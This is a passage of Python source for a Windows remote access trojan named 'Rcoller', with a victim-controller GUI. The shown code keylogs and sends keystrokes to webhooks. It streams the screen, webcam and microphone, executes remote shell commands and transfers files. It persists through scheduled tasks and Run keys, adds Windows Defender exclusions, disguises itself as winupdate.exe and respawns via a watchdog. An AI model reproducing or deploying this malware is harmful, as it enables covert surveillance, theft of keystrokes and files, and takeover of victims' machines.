        for hook in hooks:
            try:
                req = urllib.request.Request(
                    hook, data=json.dumps({"content": body}).encode(),
                    headers={"Content-Type": "application/json",
                             "User-Agent": "Mozilla/5.0"})
                urllib.request.urlopen(req, timeout=10).read()
                ok = True
            except Exception:
                pass
    if ok:
        kl_clear_disk()


def kl_flusher():
    while KL["active"]:
        time.sleep(2.0)
        kl_flush()
    kl_flush()


def kl_start():
    if KL["active"] or not KL_CAPABLE:
        return
    KL["active"] = True
    KL["thread"] = threading.Thread(target=kl_thread, daemon=True)
    KL["thread"].start()
    KL["flusher"] = threading.Thread(target=kl_flusher, daemon=True)
    KL["flusher"].start()


def kl_stop():
    if not KL["active"]:
        return
    KL["active"] = False
    try:
        u32.PostThreadMessageW(KL["tid"], 0x0012, 0, 0)
    except Exception:
        pass


def run_cmd(cmd, cwd=None):
    p = None
    try:
        p = subprocess.Popen(cmd, shell=True, cwd=cwd,
                             stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT,
                             stdin=subprocess.DEVNULL,
                             creationflags=CREATE_NO_WINDOW)
        return p.communicate(timeout=90)[0].decode("mbcs", "replace")
    except subprocess.TimeoutExpired:
        try:
            if p:
                p.kill()
                p.communicate(timeout=5)
        except Exception:
            pass
        return "timeout"
    except Exception as e:
        return "err: %s" % e


def ls(path):
    out = []
    try:
        for n in os.listdir(path):
            p = os.path.join(path, n)
            try:
                d = os.path.isdir(p)
                s = 0 if d else os.path.getsize(p)
            except Exception:
                d, s = False, 0
            out.append({"n": n, "d": d, "s": s})
    except Exception as e:
        return {"p": path, "e": str(e), "i": []}
    out.sort(key=lambda x: (not x["d"], x["n"].lower()))
    return {"p": path, "e": "", "i": out}


def set_policy(name, on):
    import winreg
    key = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"
    try:
        k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, key, 0,
                               winreg.KEY_SET_VALUE)
        if on:
            winreg.SetValueEx(k, name, 0, winreg.REG_DWORD, 1)
        else:
            try:
                winreg.DeleteValue(k, name)
            except Exception:
                pass
        winreg.CloseKey(k)
        return True
    except Exception as e:
        log("policy %s: %s" % (name, e))
        return False


def _cmd_for(exe=None, extra=None):
    if extra is None:
        extra = PERSIST_ARGS
    if FROZEN:
        return ('"%s" %s' % (exe or selfexe(), extra)).strip()
    return ('"%s" "%s" %s' % (sys.executable,
                              os.path.abspath(sys.argv[0]), extra)).strip()


def _sh(cmd):
    try:
        subprocess.call(cmd, shell=True, creationflags=CREATE_NO_WINDOW,
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception as e:
        log("cmd: %s" % e)


def boot_script(cmd):
    p = os.path.join(target_dir(), "run.vbs")
    body = ('Set s = CreateObject("WScript.Shell")\r\n'
            's.Run "%s", 0, False\r\n' % cmd.replace('"', '""'))
    try:
        os.makedirs(target_dir(), exist_ok=True)
        with open(p, "w", encoding="utf-16") as f:
            f.write(body)
        return p
    except Exception as e:
        log("vbs: %s" % e)
        return ""


def persist(cmd=None):
    if cmd is None:
        cmd = _cmd_for()
    vbs = boot_script(cmd)
    run = ('wscript.exe //nologo //B \\"%s\\"' % vbs) if vbs else cmd
    _sh('schtasks /create /tn "%s" /tr "%s" /sc onlogon /rl highest /f'
        % (TASK_NAME, run))
    _sh('reg add "%s" /v %s /t REG_SZ /d "%s" /f' % (RUN_KEY, TASK_NAME, run))
    log("persist %s" % cmd)


def unpersist():
    _sh('schtasks /delete /tn "%s" /f' % TASK_NAME)
    _sh('reg delete "%s" /v %s /f' % (RUN_KEY, TASK_NAME))
    try:
        p = os.path.join(target_dir(), "run.vbs")
        if os.path.exists(p):
            os.remove(p)
    except Exception:
        pass


def add_exclusion(path, exe):
    ps = ('Add-MpPreference -ExclusionPath "%s" -ErrorAction SilentlyContinue;'
          'Add-MpPreference -ExclusionProcess "%s" -ErrorAction '
          'SilentlyContinue' % (path, os.path.basename(exe)))
    try:
        subprocess.Popen(["powershell", "-NoProfile", "-WindowStyle", "Hidden",
                          "-Command", ps], creationflags=CREATE_NO_WINDOW,
                         close_fds=True)
    except Exception:
        pass


def drop_exclusion():
    folder = target_dir()
    me = os.path.basename(selfexe())
    ps = ('Remove-MpPreference -ExclusionPath "%s" -ErrorAction '
          'SilentlyContinue;Remove-MpPreference -ExclusionProcess "%s" '
          '-ErrorAction SilentlyContinue' % (folder, me))
    try:
        subprocess.Popen(["powershell", "-NoProfile", "-WindowStyle", "Hidden",
                          "-Command", ps], creationflags=CREATE_NO_WINDOW,
                         close_fds=True)
    except Exception:
        pass


def install():
    d = target_dir()
    dst = os.path.join(d, "winupdate.exe")
    src = selfexe()
    same = os.path.abspath(src) == os.path.abspath(dst)
    try:
        os.makedirs(d, exist_ok=True)
    except Exception:
        pass
    if not same:
        try:
            shutil.copy2(src, dst)
        except Exception as e:
            log("copy: %s" % e)
    add_exclusion(d, dst)
    persist(_cmd_for(dst))
    return dst


def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def platform_system():
    try:
        import platform
        return platform.system()
    except Exception:
        return "Windows"


def platform_release():
    try:
        import platform
        return platform.release()
    except Exception:
        return "?"


def info():
    d = {"name": CFG.get("name", "client"),
         "user": os.environ.get("USERNAME", "?"),
         "host": socket.gethostname(),
         "os": "%s %s" % (platform_system(), platform_release()),
         "admin": is_admin(), "pid": os.getpid(), "exe": selfexe(),
         "dir": target_dir(), "keylog": KL_CAPABLE,
         "target": "%s:%s" % (CFG.get("host") or "lan", CFG.get("port"))}
    try:
        d["ip"] = socket.gethostbyname(socket.gethostname())
    except Exception:
        d["ip"] = "?"
    return d


def elevate():
    if SKIP_ELEVATE or not CFG.get("admin") or is_admin():
        return False
    if "--elevated" in sys.argv:
        return False
    extra = " ".join(sys.argv[1:])
    try:
        if FROZEN:
            rc = ctypes.windll.shell32.ShellExecuteW(
                None, "runas", selfexe(), (extra + " --elevated").strip(),
                None, 1)
        else:
            rc = ctypes.windll.shell32.ShellExecuteW(
                None, "runas", sys.executable,
                ('"%s" %s --elevated'
                 % (os.path.abspath(sys.argv[0]), extra)).strip(), None, 1)
    except Exception:
        return False
    return int(rc or 0) > 32


class Client:
    def __init__(self, sock):
        self.sock = sock
        self.wlock = threading.Lock()
        self.alive = True
        self.screen_on = False
        self.cam_on = False
        self.mic_on = False
        self.wiped = False
        self.up = None
        self.geom_sent = False

    def send(self, code, payload=b""):
        if isinstance(payload, str):
            payload = payload.encode("utf-8", "replace")
        head = struct.pack(">I", len(payload) + 1) + code.encode("ascii")
        with self.wlock:
            try:
                self.sock.sendall(head + payload)
            except Exception:
                self.alive = False
                try:
                    self.sock.close()
                except Exception:
                    pass

    def js(self, obj):
        self.send("J", json.dumps(obj))

    def err(self, msg):
        self.js({"t": "err", "o": str(msg)})

    def run(self):
        self.send("H", json.dumps(info()))
        CAM["sink"] = self.js
        kl_start()
        threading.Thread(target=self.stream, daemon=True).start()
        while self.alive:
            hdr = recv_exact(self.sock, 4)
            if not hdr:
                break
            n = struct.unpack(">I", hdr)[0]
            if n <= 0 or n > 64 * 1024 * 1024:
                break
            body = recv_exact(self.sock, n)
            if not body:
                break
            code = body[:1].decode("ascii", "replace")
            payload = body[1:]
            try:
                if code == "J":
                    self.dispatch(json.loads(payload.decode("utf-8",
                                                            "replace")))
                elif code == "U":
                    self.up_chunk(payload)
            except Exception as e:
                self.err("dispatch: %s" % e)
        self.alive = False
        self.screen_on = False
        self.cam_on = False
        mic_stop()
        cam_close(quiet=True)
        try:
            self.sock.close()
        except Exception:
            pass

    def stream(self):
        last_s = 0.0
        last_c = 0.0
        while self.alive:
            time.sleep(0.04)
            now = time.time()
            if self.screen_on and now - last_s > 0.55:
                last_s = now
                try:
                    step = 2 if u32.GetSystemMetrics(0) > 1600 else 1
                    shot = grab(step)
                    if shot:
                        w, h, png, vx, vy = shot
                        if not self.geom_sent:
                            self.js({"t": "geom", "w": w, "h": h, "s": step,
                                     "x": vx, "y": vy})
                            self.geom_sent = True
                        self.send("S", png)
                except Exception as e:
                    log("grab: %s" % e)
            if self.cam_on and now - last_c > 0.15:
                last_c = now
                jpg = cam_grab()
                if jpg:
                    self.send("C", jpg)

    def dispatch(self, d):
        global KL_CAPABLE
        t = d.get("t")
        if t == "sh":
            self.js({"t": "sh", "o": run_cmd(d.get("c", ""), d.get("w"))})
        elif t == "ps":
            self.js({"t": "ps", "o": run_cmd("tasklist /fo csv /nh")})
        elif t == "kill":
            self.js({"t": "sh", "o": run_cmd(
                'taskkill /f /pid %s' % d.get("p"))})
        elif t == "ls":
            self.js({"t": "ls", "o": ls(d.get("p") or "C:\\")})
        elif t == "del":
            p = d.get("p")
            try:
                if os.path.isdir(p):
                    shutil.rmtree(p)
                else:
                    os.remove(p)
                self.js({"t": "ls", "o": ls(os.path.dirname(p))})
            except Exception as e:
                self.err("del: %s" % e)
        elif t == "mv":
            try:
                shutil.move(d.get("a"), d.get("b"))
                self.js({"t": "ls", "o": ls(os.path.dirname(d.get("a")))})
            except Exception as e:
                self.err("mv: %s" % e)
        elif t == "mkdir":
            try:
                os.makedirs(d.get("p"), exist_ok=True)
                self.js({"t": "ls", "o": ls(d.get("p"))})
            except Exception as e:
                self.err("mkdir: %s" % e)
        elif t == "run":
            try:
                os.startfile(d.get("p"))
                self.js({"t": "note", "o": "launched"})
            except Exception as e:
                self.err("run: %s" % e)
        elif t == "dl":
            self.send_file(d.get("p"))
        elif t == "upstart":
            try:
                if self.up:
                    try:
                        self.up.close()
                    except Exception:
                        pass
                    self.up = None
                self.up = open(d.get("p"), "wb")
                self.js({"t": "upok", "id": d.get("id")})
            except Exception as e:
                self.err("up: %s" % e)
        elif t == "upend":
            try:
                if self.up:
                    self.up.close()
                self.up = None
                self.js({"t": "note", "o": "upload done"})
            except Exception as e:
                self.err("upend: %s" % e)
        elif t == "dlcancel":
            if self.up:
                try:
                    self.up.close()
                except Exception:
                    pass
                self.up = None
            self.js({"t": "note", "o": "upload cancelled"})
        elif t == "clip":
            self.js({"t": "clip", "o": set_clip(d.get("s", ""))})
        elif t == "getclip":
            self.js({"t": "getclip", "o": get_clip()})
        elif t == "shot":
            self.geom_sent = False
            self.screen_on = True
        elif t == "shotoff":
            self.screen_on = False
        elif t == "mi":
            mouse_in(d)
        elif t == "ki":
            key_in(d)
        elif t == "cam":
            CAM["sink"] = self.js
            CAM["note"] = ""
            if d.get("i") is not None:
                cam_close(quiet=True)
                try:
                    CAM["idx"] = max(0, min(9, int(d.get("i"))))
                except Exception:
                    CAM["idx"] = 0
            self.cam_on = True
            threading.Thread(target=cam_open, daemon=True).start()
        elif t == "camoff":
            self.cam_on = False
            cam_close()
        elif t == "mic":
            self.mic_on = True
            mic_start(self._mic)
        elif t == "micoff":
            self.mic_on = False
            mic_stop()
        elif t == "black":
            spawn(["--black"], hidden=False)
        elif t == "msg":
            threading.Thread(target=u32.MessageBoxW, daemon=True,
                             args=(None, d.get("o", ""), d.get("c", "Rcoller"),
                                   0x40)).start()
        elif t == "pol":
            ok = set_policy(d.get("k"), bool(d.get("on")))
            self.js({"t": "note", "o": ("policy %s %s"
                     % (d.get("k"), "on" if d.get("on") else "off"))
                     if ok else "policy failed"})
        elif t == "persist":
            persist()
            self.js({"t": "note", "o": "persisted"})
        elif t == "unpersist":
            unpersist()
            self.js({"t": "note", "o": "persistence removed"})
        elif t == "install":
            self.js({"t": "note", "o": "installed " + install()})
        elif t == "log":
            p = os.path.join(target_dir(), LOG_FILE)
            try:
                with open(p, encoding="utf-8", errors="replace") as f:
                    txt = f.read()[-20000:]
            except Exception as e:
                txt = "no log: %s" % e
            self.js({"t": "log", "o": txt})
        elif t == "klget":
            self.js({"t": "kl", "o": KL["recent"]})
        elif t == "klclear":
            KL["recent"] = ""
            kl_clear_disk()
        elif t == "live":
            for k in ("webhook", "webhook2", "keylog", "kl_letters",
                      "kl_numbers", "kl_special", "kl_ctrl", "kl_tabs"):
                if k in d:
                    CFG[k] = d[k]
            KL_CAPABLE = bool(CFG.get("keylog"))
            if KL_CAPABLE:
                kl_start()
            else:
                kl_stop()
            self.js({"t": "note", "o": "config updated"})
        elif t == "selfdestruct":
            self.c_cleanup()
        elif t == "remove":
            self.c_remove(d)
        elif t == "bye":
            self.alive = False

    def _mic(self, pcm):
        self.send("M", pcm)

    def send_file(self, path):
        try:
            self.js({"t": "dlstart", "n": os.path.basename(path),
                     "s": os.path.getsize(path)})
            with open(path, "rb") as f:
                while True:
                    b = f.read(65536)
                    if not b:
                        break
                    self.send("B", b)
            self.js({"t": "dlend"})
        except Exception as e:
            self.err("dl: %s" % e)

    def up_chunk(self, data):
        try:
            if self.up:
                self.up.write(data)
        except Exception as e:
            self.err("up: %s" % e)

    def c_cleanup(self):
        try:
            kl_flush()
        except Exception:
            pass
        for p in (keys_path(), os.path.join(target_dir(), LOG_FILE)):
            try:
                if os.path.exists(p):
                    os.remove(p)
            except Exception:
                pass
        try:
            threading.Thread(target=drop_exclusion, daemon=True).start()
        except Exception:
            pass
        try:
            u32.FindWindowW.restype = ctypes.c_void_p
            u32.PostMessageW.argtypes = [ctypes.c_void_p, ctypes.c_uint,
                                         ctypes.c_size_t, ctypes.c_ssize_t]
            for title in ("Rcoller", "RcollerBlack"):
                hwnd = u32.FindWindowW(None, title)
                if hwnd:
                    u32.PostMessageW(hwnd, WM_CLOSE, 0, 0)
        except Exception:
            pass
        log("cleanup, still connected")
        self.js({"t": "note", "o": "cleaned up, still connected"})

    def c_remove(self, d):
        if self.wiped:
            return
        self.wiped = True
        try:
            self.send("J", json.dumps({"t": "bye"}))
        except Exception:
            pass
        threading.Thread(target=self._wipe, daemon=True).start()

    def _wipe(self):
        log("full remove")
        self.alive = False
        try:
            kl_stop()
            kl_flush()
        except Exception:
            pass
        mic_stop()
        cam_close(quiet=True)
        unpersist()
        folder = target_dir()
        me = selfexe()
        targets = []
        for p in (os.path.join(folder, "winupdate.exe"),
                  os.path.join(folder, "winupdate.py"),
                  os.path.join(folder, "run.vbs"),
                  os.path.join(folder, LOG_FILE), keys_path(), folder, me):
            if p and p not in targets:
                targets.append(p)
        ps = []
        for n in (os.path.basename(me), "winupdate.exe"):
            if n:
                ps.append('taskkill /f /im "%s" 2>$null' % n)
        ps.append("Start-Sleep -Seconds 1")
        for p in targets:
            ps.append('Remove-Item -LiteralPath "%s" -Recurse -Force '
                      '-ErrorAction SilentlyContinue' % p)
        flags = DETACHED_PROCESS | CREATE_NO_WINDOW
        try:
            subprocess.Popen(["powershell", "-NoProfile", "-WindowStyle",
                              "Hidden", "-Command", ";".join(ps)],
                             creationflags=flags, close_fds=True)
        except Exception:
            pass
        try:
            threading.Thread(target=drop_exclusion, daemon=True).start()
        except Exception:
            pass
        try:
            u32.FindWindowW.restype = ctypes.c_void_p
            u32.PostMessageW.argtypes = [ctypes.c_void_p, ctypes.c_uint,
                                         ctypes.c_size_t, ctypes.c_ssize_t]
            hwnd = u32.FindWindowW(None, "Rcoller")
            if hwnd:
                u32.PostMessageW(hwnd, WM_CLOSE, 0, 0)
        except Exception:
            pass
        time.sleep(0.5)
        os._exit(0)


def black_window():
    import tkinter as tk
    r = tk.Tk()
    r.title("RcollerBlack")
    r.configure(bg="black")
    r.attributes("-fullscreen", True)
    r.attributes("-topmost", True)
    r.config(cursor="none")
    tk.Label(r, text="", bg="black").pack()
    r.bind("<Escape>", lambda e: r.destroy())
    r.mainloop()


def discover():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", CFG["port"]))
    while True:
        try:
            data, addr = s.recvfrom(64)
        except Exception:
            continue
        if data.startswith(DISCOVER):
            try:
                s.sendto(ANSWER, addr)
            except Exception:
                pass
            try:
                return prep(socket.create_connection((addr[0], CFG["port"]),
                                                     timeout=6))
            except Exception:
                pass


def try_once(addr):
    try:
        return prep(socket.create_connection((addr, CFG["port"]), timeout=4))
    except Exception:
        return None


def session(addr):
    while True:
        sock = try_once(addr)
        while not sock:
            time.sleep(3)
            sock = try_once(addr)
        log("connected %s" % (sock.getpeername(),))
        c = Client(sock)
        try:
            c.run()
        except Exception as e:
            log("session: %s" % e)
        if c.wiped:
            return
        time.sleep(2)


def main():
    global SKIP_CONSOLE
    boot = "--boot" in sys.argv
    if boot:
        SKIP_CONSOLE = True
    ensure_console()
    log("start argv=%s" % sys.argv)
    if boot and "--elevated" not in sys.argv:
        deadline = time.time() + 6
        while time.time() < deadline and not _dup_running():
            time.sleep(0.4)
        if _dup_running():
            log("boot: another instance already running")
            return
    if elevate():
        log("relaunched elevated, parent exits")
        if CFG.get("debug"):
            time.sleep(2)
        os._exit(0)
    if CFG.get("persist") and FROZEN:
        install()
    if not SKIP_MUTEX and not single_instance():
        log("already running")
        return
    host = CFG.get("host")
    targets = []
    if host:
        targets.append(host)
    if CFG.get("local") and "127.0.0.1" not in targets:
        targets.append("127.0.0.1")
    if not targets:
        log("target=lan")
        while True:
            sock = discover()
            log("connected %s" % (sock.getpeername(),))
            c = Client(sock)
            try:
                c.run()
            except Exception as e:
                log("session: %s" % e)
            if c.wiped:
                return
            time.sleep(2)
    log("targets=%s" % ",".join(targets))
    for a in targets:
        threading.Thread(target=session, args=(a,), daemon=True).start()
    while True:
        time.sleep(3600)


if __name__ == "__main__":
    if "--black" in sys.argv:
        black_window()
    else:
        try:
            main()
        except Exception:
            log("fatal: %s" % traceback.format_exc())
            time.sleep(3)
'''

DUAL_SRC = r'''import os, sys, time, ctypes, shutil, subprocess, traceback, threading

HERE = os.path.dirname(os.path.abspath(
    sys.executable if getattr(sys, "frozen", False) else sys.argv[0]))
sys.path.insert(0, HERE)

import rcoller_client as C
import rcoller_ctl as G

k32 = ctypes.WinDLL("kernel32", use_last_error=True)
u32 = ctypes.WinDLL("user32", use_last_error=True)
k32.GetConsoleWindow.restype = ctypes.c_void_p
k32.AllocConsole.restype = ctypes.c_bool
k32.FreeConsole.restype = ctypes.c_bool
k32.SetConsoleTitleW.argtypes = [ctypes.c_wchar_p]
k32.CloseHandle.argtypes = [ctypes.c_void_p]
u32.ShowWindow.argtypes = [ctypes.c_void_p, ctypes.c_int]
u32.SetForegroundWindow.argtypes = [ctypes.c_void_p]
u32.BringWindowToTop.argtypes = [ctypes.c_void_p]
u32.MessageBoxW.argtypes = [ctypes.c_void_p, ctypes.c_wchar_p,
                            ctypes.c_wchar_p, ctypes.c_uint]

SW_SHOW = 5
DETACHED = 0x00000008
NO_WINDOW = 0x08000000
BREAKAWAY = 0x01000000
MUTEX_NAME = "Local\\RcollerHostSvc"
FROZEN = getattr(sys, "frozen", False)
LOG = os.path.join(C.target_dir(), "dualhook.log")
CHILD = {"p": None}
WATCH = {"on": False, "spawns": []}


def log(msg):
    line = "%s %s\n" % (time.strftime("%H:%M:%S"), msg)
    try:
        os.makedirs(C.target_dir(), exist_ok=True)
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(line)
    except Exception:
        pass


def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def elevate():
    if is_admin() or "--elevated" in sys.argv:
        return False
    try:
        rc = ctypes.windll.shell32.ShellExecuteW(
            None, "runas", sys.executable, "--elevated", None, 1)
    except Exception:
        return False
    return int(rc or 0) > 32


def console():
    hwnd = k32.GetConsoleWindow()
    if not hwnd:
        try:
            k32.FreeConsole()
        except Exception:
            pass
        if not k32.AllocConsole():
            return
        hwnd = k32.GetConsoleWindow()
    if hwnd:
        u32.ShowWindow(hwnd, SW_SHOW)
        u32.SetForegroundWindow(hwnd)
    try:
        k32.SetConsoleTitleW("Rcoller by @gitjappa - attacker console")
    except Exception:
        pass
    try:
        sys.stdout = open("CONOUT$", "w", encoding="utf-8", buffering=1)
        sys.stderr = open("CONOUT$", "w", encoding="utf-8", buffering=1)
        sys.stdin = open("CONIN$", "r", encoding="utf-8", buffering=1)
    except Exception:
        pass


def tk_selftest():
    try:
        import tkinter as _tk
        r = _tk.Tk()
        r.withdraw()
        r.update_idletasks()
        r.destroy()
        return ""
    except Exception:
        return traceback.format_exc()


def client_alive():
    h = None
    try:
        h = k32.CreateMutexW(None, False, MUTEX_NAME)
        if not h:
            return False
        if ctypes.get_last_error() == 183:
            return True
        return False
    except Exception:
        return False
    finally:
        try:
            if h:
                k32.CloseHandle(h)
        except Exception:
            pass


def copy_self(dst):
    src = C.selfexe()
    if os.path.abspath(src) == os.path.abspath(dst):
        return True
    for _ in range(4):
        try:
            shutil.copy2(src, dst)
            return True
        except Exception:
            try:
                subprocess.call(["taskkill", "/f", "/im", "winupdate.exe"],
                                stdout=subprocess.DEVNULL,
                                stderr=subprocess.DEVNULL,
                                creationflags=NO_WINDOW)
            except Exception:
                pass
            time.sleep(0.5)
    return False


def spawn_client():
    d = C.target_dir()
    dst = os.path.join(d, "winupdate.exe")
    try:
        os.makedirs(d, exist_ok=True)
    except Exception:
        pass
    stale = True
    try:
        stale = (not os.path.exists(dst)
                 or os.path.getsize(dst) != os.path.getsize(C.selfexe()))
    except Exception:
        pass
    if stale and not copy_self(dst):
        log("copy failed")
    if FROZEN:
        cmd = [dst, "--child"]
    else:
        cmd = [sys.executable, os.path.abspath(sys.argv[0]), "--child"]
    for flags in (DETACHED | NO_WINDOW | BREAKAWAY, DETACHED | NO_WINDOW):
        try:
            p = subprocess.Popen(cmd, creationflags=flags, close_fds=True)
            CHILD["p"] = p
            return p.pid
        except Exception:
            continue
    return 0


def watchdog(dst):
    while True:
        time.sleep(3)
        p = CHILD["p"]
        if p is None or p.poll() is None:
            continue
        log("client exited rc=%s" % p.returncode)
        CHILD["p"] = None
        if not os.path.exists(dst):
            log("binary gone (removed), watchdog stops")
            return
        if client_alive():
            continue
        now = time.time()
        WATCH["spawns"] = [t for t in WATCH["spawns"] if now - t < 60]
        if len(WATCH["spawns"]) >= 6:
            log("too many respawns, watchdog stops")
            return
        WATCH["spawns"].append(now)
        time.sleep(1.5)
        pid = spawn_client()
        log("watchdog respawn pid=%s" % (pid or "?"))


def start_client():
    def work():
        try:
            dst = os.path.join(C.target_dir(), "winupdate.exe")
            if client_alive():
                log("client already alive, not spawning")
            else:
                pid = spawn_client()
                log("client spawn pid=%s" % (pid or "?"))
            try:
                C.persist(C._cmd_for(dst, "--child --boot"))
                log("persist set for %s" % dst)
            except Exception:
                log("persist failed")
            if not WATCH["on"]:
                WATCH["on"] = True
                threading.Thread(target=watchdog, args=(dst,),
                                 daemon=True).start()
        except Exception:
            log("start_client failed: %s" % traceback.format_exc())
    threading.Thread(target=work, daemon=True).start()


def run_launcher():
    console()
    log("launcher start admin=%s argv=%s" % (is_admin(), sys.argv))
    err = tk_selftest()
    if err:
        log("tk self-test FAILED: %s" % err)
        try:
            print(err)
        except Exception:
            pass
        u32.MessageBoxW(None, "Tk self-test failed, the panel cannot be "
                        "created:\n\n%s" % err[-1200:], "Rcoller", 0x10)
    try:
        G.run_app(start_client)
        log("panel closed")
    except Exception:
        tb = traceback.format_exc()
        log("controller crash: %s" % tb)
        try:
            print(tb)
        except Exception:
            pass
        u32.MessageBoxW(None, "Panel failed:\n\n%s\n\nlog: %s"
                        % (tb[-1400:], LOG), "Rcoller", 0x10)
        if k32.GetConsoleWindow():
            try:
                input()
                return
            except Exception:
                pass
        time.sleep(30)


def main():
    if "--black" in sys.argv:
        C.black_window()
        return
    if "--child" in sys.argv:
        C.CFG["local"] = True
        if not C.CFG.get("host"):
            C.CFG["host"] = "127.0.0.1"
        C.SKIP_ELEVATE = True
        C.SKIP_CONSOLE = True
        C.PERSIST_ARGS = "--child --boot"
        C.main()
        return
    if elevate():
        log("elevated, parent exits")
        time.sleep(0.4)
        return
    try:
        run_launcher()
    except Exception:
        tb = traceback.format_exc()
        log("launcher crash: %s" % tb)
        u32.MessageBoxW(None, "Launcher failed:\n\n%s\n\nlog: %s"
                        % (tb[-1400:], LOG), "Rcoller", 0x10)
        time.sleep(15)


if __name__ == "__main__":
    main()
'''

def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        c = sock.recv(n - len(buf))
        if not c:
            return b""
        buf += c
    return buf


def fmt_size(n):
    for u in ("B", "KB", "MB", "GB", "TB"):
        if n < 1024:
            return "%d %s" % (n, u)
        n //= 1024
    return "%d TB" % n


class Victim:
    def __init__(self, app, sock, addr):
        self.app = app
        self.sock = sock
        self.addr = addr
        self.wlock = threading.Lock()
        self.alive = True
        self.info = {}
        self.iid = ""
        self.wins = {}
        self.screen = False
        self.cam = False
        self.mic = False

    def send(self, code, payload=b""):
        if isinstance(payload, str):
            payload = payload.encode("utf-8", "replace")
        head = struct.pack(">I", len(payload) + 1) + code.encode("ascii")
        with self.wlock:
            try:
                self.sock.sendall(head + payload)
            except Exception:
                self.alive = False
                try:
                    self.sock.close()
                except Exception:
                    pass

    def js(self, obj):
        self.send("J", json.dumps(obj))

    def reader(self):
        while self.alive:
            try:
                hdr = recv_exact(self.sock, 4)
                if not hdr:
                    break
                n = struct.unpack(">I", hdr)[0]
                if n <= 0 or n > 64 * 1024 * 1024:
                    break
                body = recv_exact(self.sock, n)
                if not body:
                    break
                code = body[:1].decode("ascii", "replace")
                self.app.post(self.app.on_frame, self, code, body[1:])
            except Exception:
                break
        self.app.post(self.app.gone, self)


class Broadcaster(threading.Thread):
    def __init__(self, app):
        super().__init__(daemon=True)
        self.app = app
        self.on = True

    def run(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        while self.on:
            try:
                s.sendto(DISCOVER, ("255.255.255.255", self.app.port))
            except Exception:
                pass
            time.sleep(3)


class ToolWin(tk.Toplevel):
    tool = ""
    label = ""

    def __init__(self, app, v):
        super().__init__(app.root)
        self.app = app
        self.v = v
        self.configure(bg=P["bg"])
        self.title("%s - %s @ %s" % (self.label, v.info.get("name", "client"),
                                     v.info.get("host", "?")))
        self.geometry("980x640")
        self.minsize(560, 380)
        self.protocol("WM_DELETE_WINDOW", self.close)
        self.build()

    def build(self):
        pass

    def retheme(self):
        try:
            self.configure(bg=P["bg"])
        except Exception:
            pass
        self.app.recolor(self)

    def close(self):
        try:
            self.on_close()
        except Exception:
            pass
        self.v.wins.pop(self.tool, None)
        try:
            self.destroy()
        except Exception:
            pass

    def on_close(self):
        pass


class ScreenWin(ToolWin):
    tool = "screen"
    label = "Screen"

    def build(self):
        self.geometry("1120x700")
        self.photo = None
        self.step = 1
        self.k = 1
        self.ox = 0
        self.oy = 0
        self.last_move = 0.0
        self.mouse_on = False
        self.key_on = False
        self.shift = False
        self.ctrl = False
        self.alt = False
        self.auto_shift = False
        self.paused = False

        bar = ttk.Frame(self, style="TFrame")
        bar.pack(fill="x", padx=10, pady=(8, 4))
        self.b_mouse = tk.Button(bar, text="Mouse", bd=0, relief="flat",
                                 bg=OFF_BG, activebackground=OFF_BG,
                                 fg="#ffffff", cursor="hand2",
                                 highlightthickness=0,
                                 command=self.toggle_mouse)
        self.b_mouse.pack(side="left", padx=(0, 4))
        self.b_key = tk.Button(bar, text="Keys", bd=0, relief="flat",
                               bg=OFF_BG, activebackground=OFF_BG,
                               fg="#ffffff", cursor="hand2",
                               highlightthickness=0, command=self.toggle_key)
        self.b_key.pack(side="left")
        ttk.Button(bar, text="Pause",
                   command=self.toggle_pause).pack(side="left", padx=8)
        ttk.Label(bar, style="Muted.TLabel",
                  text="click the view to capture keys").pack(side="left",
                                                             padx=8)

        self.disp = ttk.Label(self, style="TLabel", anchor="center",
                              takefocus=1)
        self.disp.pack(fill="both", expand=True, padx=10, pady=(0, 10))
        self.disp.bind("<ButtonPress-1>", lambda e: self.btn(e, "down", 1))
        self.disp.bind("<ButtonRelease-1>", lambda e: self.btn(e, "up", 1))
        self.disp.bind("<ButtonPress-3>", lambda e: self.btn(e, "down", 3))
        self.disp.bind("<ButtonRelease-3>", lambda e: self.btn(e, "up", 3))
        self.disp.bind("<ButtonPress-2>", lambda e: self.btn(e, "down", 2))
        self.disp.bind("<ButtonRelease-2>", lambda e: self.btn(e, "up", 2))
        self.disp.bind("<Motion>", self.on_move)
        self.disp.bind("<MouseWheel>", self.on_wheel)
        self.disp.bind("<KeyPress>", self.on_key)
        self.disp.bind("<KeyRelease>", self.on_key_up)
        self.start()

    def on_close(self):
        if not self.paused:
            self.v.js({"t": "shotoff"})
            self.v.screen = False

    def start(self):
        if self.paused:
            return
        self.v.js({"t": "shot"})

    def toggle_pause(self):
        self.paused = not self.paused
        self.v.js({"t": "shotoff" if self.paused else "shot"})

    def _paint(self, b, on):
        b.configure(bg=ON_BG if on else OFF_BG,
                    activebackground=ON_BG if on else OFF_BG)

    def toggle_mouse(self):
        self.mouse_on = not self.mouse_on
        self._paint(self.b_mouse, self.mouse_on)
        self.disp.focus_set()

    def toggle_key(self):
        self.key_on = not self.key_on
        self._paint(self.b_key, self.key_on)
        if self.key_on:
            self.disp.focus_set()

    def _coords(self, e):
        if not self.photo:
            return None
        scale = self.step * self.k
        ox = (self.disp.winfo_width() - self.photo.width()) // 2
        oy = (self.disp.winfo_height() - self.photo.height()) // 2
        return (int((e.x - ox) * scale) + self.ox,
                int((e.y - oy) * scale) + self.oy)

    def on_move(self, e):
        if not self.mouse_on:
            return
        now = time.time()
        if now - self.last_move < 0.03:
            return
        self.last_move = now
        c = self._coords(e)
        if c:
            self.v.js({"t": "mi", "e": "move", "x": c[0], "y": c[1]})

    def btn(self, e, kind, num):
        self.disp.focus_set()
        if not self.mouse_on:
            return
        c = self._coords(e)
        if c:
            self.v.js({"t": "mi", "e": kind, "b": num, "x": c[0], "y": c[1]})

    def on_wheel(self, e):
